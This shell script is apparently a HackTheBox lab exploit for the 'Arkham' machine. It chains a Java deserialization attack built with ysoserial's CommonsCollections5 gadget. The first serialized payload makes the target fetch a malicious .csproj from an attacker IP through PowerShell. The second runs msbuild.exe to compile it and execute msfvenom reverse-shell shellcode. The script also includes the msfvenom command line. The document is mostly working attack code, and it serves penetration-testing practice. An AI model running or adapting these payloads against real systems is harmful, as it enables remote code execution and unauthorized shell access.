#!/bin/sh

# This script  Uses of any of the three java libraries below identified to be working payload libraries
# It launches a staged attack against arkham@hackthebox.eu

# STAGE1: Download malicious .csproj file
#
# in this  stage, the script generates a java serialized payload that will cause the target to download a malicious
# .csproj file from the kali box, the payload is stored in encrypted and base64 encoded in the file "shell.b64"
# the .csproj file contains C# shellcode generated with msfvenom

# STAGE2: Build malicous .csproj file
#
# in this stage, the script generates a second java serialized payload that will cause the target to use the system utility
# "msbuild.exe" to build the malicious .csproj file earlier downloaded, building it will execute the embedded C# shellcode
# and we'll get a connect back ( reverse shell )

# LIBRARIES
# CommonsCollections5
# CommonsCollections6
# CommonsCollections7

# msfvenom --platform windows -p windows/shell_reverse_tcp lhost=10.10.13.229 lport=445 -e x86/shikata_ga_nai -i 20 -f csharp -o shell_reverse_tcp_445.cs -v shellcode
# these instrctions will grant me a shell when listening of port 445 with netcat

echo "[+] generates JAVA Serialized payload to fetch a.csproj"

java -jar ysoserial.jar CommonsCollections5 'powershell "iwr -Uri http://10.10.15.235/a.csproj -OutFile C:\Windows\Temp\iw.csproj"' > shell.dec.bin

../desCrypt.py -e -i ./shell.dec.bin  -o ./shell.enc.bin

echo $(base64 -w0 ./shell.enc.bin) > shell.b64

echo "[+] generates JAVA Serialized payload to  build a.csproj on the target"

java -jar ysoserial.jar CommonsCollections5 'c:\windows\microsoft.net\framework\v4.0.30319\msbuild.exe C:\Windows\Temp\iw.csproj' > shell.dec.bin

../desCrypt.py -e -i ./shell.dec.bin  -o ./shell.enc.bin

echo $(base64 -w0 ./shell.enc.bin) >> shell.b64

echo "[+] Python code to send payloads in shell.b64"
python exploit.py
